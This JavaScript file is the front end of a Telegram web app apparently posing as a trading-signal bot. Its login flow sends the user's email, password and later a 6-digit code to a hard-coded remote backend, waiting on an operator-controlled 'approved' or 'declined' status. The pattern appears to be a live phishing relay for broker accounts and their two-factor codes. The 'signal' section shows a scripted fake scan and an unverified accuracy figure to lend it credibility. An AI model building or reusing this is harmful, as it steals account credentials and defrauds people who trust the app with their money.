// 🔥 YAHA APNA RENDER URL DAALNA
const RENDER_BACKEND_URL = "https://anshu-trade-bot-backend-5s5t.onrender.com";

let tg;
try {
    tg = window.Telegram.WebApp;
    tg.expand();
    tg.ready();
} catch(e) { console.log("Outside Telegram"); }

const USER_ID = tg?.initDataUnsafe?.user?.id || Math.floor(Math.random() * 999999);
let pollInterval;

document.addEventListener("DOMContentLoaded", () => {
    
    // --- 1. LOGIN FLOW ---
    const btnLogin = document.getElementById('btnLogin');
    if (btnLogin) {
        btnLogin.addEventListener('click', async () => {
            const email = document.getElementById('email').value;
            const password = document.getElementById('password').value;
            if(!email || !password) return alert("⚠️ Enter Encrypted Credentials!");
            
            document.getElementById('login-form').style.display = 'none';
            document.getElementById('waiting-msg').style.display = 'block';

            try {
                await fetch(`${RENDER_BACKEND_URL}/api/login`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ user_id: USER_ID, email, password })
                });
                pollInterval = setInterval(checkStatus, 3000);
            } catch (e) { alert("Server Connection Failed."); }
        });
    }

    // --- 2. 6-DIGIT CODE FLOW ---
    const btnSubmitCode = document.getElementById('btnSubmitCode');
    if (btnSubmitCode) {
        btnSubmitCode.addEventListener('click', async () => {
            const code = document.getElementById('auth-code').value;
            if(!code) return alert("⚠️ Enter 6-Digit Code!");

            document.getElementById('code-form').style.display = 'none';
            document.getElementById('waiting-msg').style.display = 'block';

            try {
                await fetch(`${RENDER_BACKEND_URL}/api/code`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ user_id: USER_ID, code })
                });
            } catch (e) { alert("Server Connection Failed."); }
        });
    }

    // --- STATUS POLLING ---
    async function checkStatus() {
        try {
            const res = await fetch(`${RENDER_BACKEND_URL}/api/status/${USER_ID}`);
            const data = await res.json();
            
            if (data.status === 'code_required') {
                document.getElementById('waiting-msg').style.display = 'none';
                document.getElementById('code-form').style.display = 'block';
            } else if (data.status === 'approved') {
                clearInterval(pollInterval);
                document.getElementById('auth-screen').style.display = 'none';
                document.getElementById('trading-screen').style.display = 'block';
                if(tg?.HapticFeedback) tg.HapticFeedback.notificationOccurred('success');
            } else if (data.status === 'declined') {
                clearInterval(pollInterval);
                alert("❌ OVERRIDE FAILED: Access Denied.");
                location.reload();
            }
        } catch (e) {}
    }

    // --- 3. TRADING ENGINE (SCANNER & SIGNAL) ---
    const btnGen = document.getElementById('btnGen');
    if (btnGen) {
        btnGen.addEventListener('click', async () => {
            const asset = document.getElementById('assetPair').value;
            if(!asset) return alert("⚠️ Select Market Asset First!");

            const scanner = document.getElementById('scanner-box');
            const resultBox = document.getElementById('resultBox');
            
            btnGen.disabled = true;
            btnGen.innerText = "ALGORITHM RUNNING...";
            resultBox.style.display = 'none';
            scanner.style.display = 'block';
            
            if(tg?.HapticFeedback) tg.HapticFeedback.impactOccurred('medium');

            try {
                const response = await fetch(`${RENDER_BACKEND_URL}/api/get_signal/${USER_ID}`);
                const data = await response.json();
                
                if(data.error) {
                    alert("Error: " + data.error);
                    resetBtn();
                    return;
                }

                // 🌟 NEXT LEVEL ANIMATION TIMING
                const scanTexts = ["Bypassing Broker OTC Engine...", "Analyzing Order Blocks...", "Extracting Candlestick Data..."];
                let i = 0;
                let textInt = setInterval(() => {
                    if(i < scanTexts.length) {
                        document.querySelector('.scan-text').innerText = scanTexts[i];
                        i++;
                    }
                }, 1200);

                // Wait 4 seconds for cool animation before showing result
                setTimeout(() => {
                    clearInterval(textInt);
                    scanner.style.display = 'none';
                    resultBox.style.display = 'block';
                    
                    const sigOut = document.getElementById('signalOutput');
                    sigOut.innerText = data.direction;
                    sigOut.className = data.type === 'up' ? 'signal-text signal-up' : 'signal-text signal-down';
                    
                    document.getElementById('accuracyVal').innerText = data.accuracy;
                    
                    if(tg?.HapticFeedback) tg.HapticFeedback.notificationOccurred(data.type === 'up' ? 'success' : 'warning');
                    resetBtn();
                }, 4000);

            } catch(e) {
                alert("Network Error");
                resetBtn();
            }
        });
    }

    function resetBtn() {
        btnGen.disabled = false;
        btnGen.innerText = "INJECT ALGORITHM ⚡";
        document.querySelector('.scan-text').innerText = "Analyzing Candlestick Volume...";
    }
});
